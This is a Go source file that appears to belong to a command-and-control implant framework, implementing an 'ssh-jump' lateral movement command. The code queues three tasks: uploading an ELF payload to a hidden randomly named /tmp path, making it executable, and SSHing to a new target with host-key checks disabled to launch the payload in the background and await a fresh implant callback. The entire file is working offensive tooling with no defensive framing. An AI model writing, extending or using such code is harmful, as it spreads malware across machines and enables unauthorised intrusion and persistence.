package agent

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"strings"
	"time"
)

// tenguSshJump queues upload → chmod → remote start via ssh (Linux lateral).
// Usage: ssh-jump [-i identity] [-a] [-p payload_resource] [-r remote_path] user@host
func (a *Agent) tenguSshJump(
	parts []string,
	reqID uint32,
	taskIDStr string,
	commandLine string,
	console func(AgentID string, Message map[string]string),
) error {
	var (
		identity    string
		useAgent    bool
		payloadName = "tengu.elf"
		remotePath  = ""
		target      string
	)

	for i := 1; i < len(parts); i++ {
		p := parts[i]
		switch p {
		case "-i", "--identity":
			if i+1 >= len(parts) {
				console(a.NameID, map[string]string{"Type": "Error", "Message": "ssh-jump: missing value for -i"})
				return nil
			}
			i++
			identity = parts[i]
		case "-a", "--agent":
			useAgent = true
		case "-p", "--payload":
			if i+1 >= len(parts) {
				console(a.NameID, map[string]string{"Type": "Error", "Message": "ssh-jump: missing value for -p"})
				return nil
			}
			i++
			payloadName = parts[i]
		case "-r", "--remote":
			if i+1 >= len(parts) {
				console(a.NameID, map[string]string{"Type": "Error", "Message": "ssh-jump: missing value for -r"})
				return nil
			}
			i++
			remotePath = parts[i]
		default:
			if strings.HasPrefix(p, "-") {
				console(a.NameID, map[string]string{"Type": "Error", "Message": "ssh-jump: unknown flag: " + p})
				return nil
			}
			if target != "" {
				console(a.NameID, map[string]string{
					"Type":    "Error",
					"Message": "ssh-jump: unexpected argument: " + p,
				})
				return nil
			}
			target = p
		}
	}

	if target == "" || !strings.Contains(target, "@") {
		console(a.NameID, map[string]string{
			"Type":    "Error",
			"Message": "Usage: ssh-jump [-i key_on_target] [-a] [-p tengu.elf] [-r /tmp/.x] user@host",
		})
		return nil
	}
	if identity != "" && useAgent {
		console(a.NameID, map[string]string{"Type": "Error", "Message": "ssh-jump: use either -i or -a, not both"})
		return nil
	}

	var payloadPath string
	var payloadData []byte
	var err error

	if strings.ContainsAny(payloadName, "/\\") {
		payloadPath = payloadName
		payloadData, err = os.ReadFile(payloadPath)
	} else if a.ResourceGet != nil {
		if path, ok := a.ResourceGet(payloadName); ok {
			payloadPath = path
			payloadData, err = os.ReadFile(path)
		} else {
			console(a.NameID, map[string]string{
				"Type":    "Error",
				"Message": "ssh-jump: payload not found in resources: " + payloadName,
			})
			return nil
		}
	} else {
		console(a.NameID, map[string]string{"Type": "Error", "Message": "ssh-jump: resource lookup unavailable"})
		return nil
	}
	if err != nil {
		console(a.NameID, map[string]string{"Type": "Error", "Message": "ssh-jump: read payload: " + err.Error()})
		return nil
	}
	if len(payloadData) < 4 || payloadData[0] != 0x7f {
		console(a.NameID, map[string]string{"Type": "Error", "Message": "ssh-jump: payload does not look like an ELF"})
		return nil
	}

	if remotePath == "" {
		var rnd [8]byte
		_, _ = rand.Read(rnd[:])
		remotePath = "/tmp/." + hex.EncodeToString(rnd[:])
	}

	created := time.Now().UTC().Format("02/01/2006 15:04:05")

	console(a.NameID, map[string]string{
		"Type": "Info",
		"Message": fmt.Sprintf(
			"Tasked Tengu ssh-jump → %s (%d bytes → %s, then ssh start)",
			target, len(payloadData), remotePath,
		),
	})

	a.AddJobToQueue(Job{
		Command:     TENGU_UPLOAD,
		RequestID:   reqID,
		TaskID:      taskIDStr,
		CommandLine: commandLine + " [1/3 upload]",
		Created:     created,
		Data:        []interface{}{remotePath, payloadData},
	})

	chmodCmd := fmt.Sprintf("chmod 700 %s", shellQuote(remotePath))
	a.AddJobToQueue(Job{
		Command:     TENGU_SHELL,
		RequestID:   reqID,
		TaskID:      taskIDStr,
		CommandLine: commandLine + " [2/3 chmod]",
		Created:     created,
		Data:        []interface{}{chmodCmd},
	})

	var sshParts []string
	sshParts = append(sshParts,
		"ssh",
		"-o", "BatchMode=yes",
		"-o", "StrictHostKeyChecking=no",
		"-o", "UserKnownHostsFile=/dev/null",
	)
	if identity != "" {
		sshParts = append(sshParts, "-i", identity)
	}
	remoteExec := fmt.Sprintf("nohup %s </dev/null >/dev/null 2>&1 &", shellQuote(remotePath))
	sshParts = append(sshParts, target, remoteExec)
	sshCmd := strings.Join(sshParts, " ")
	if useAgent {
		sshCmd = "SSH_AUTH_SOCK=\"${SSH_AUTH_SOCK}\" " + sshCmd
	}

	a.AddJobToQueue(Job{
		Command:     TENGU_SHELL,
		RequestID:   reqID,
		TaskID:      taskIDStr,
		CommandLine: commandLine + " [3/3 ssh]",
		Created:     created,
		Data:        []interface{}{sshCmd},
	})

	console(a.NameID, map[string]string{
		"Type":    "Good",
		"Message": "ssh-jump queued (3 tasks). Watch for a new Tengu callback from " + target,
	})
	return nil
}

func shellQuote(s string) string {
	if s == "" {
		return "''"
	}
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}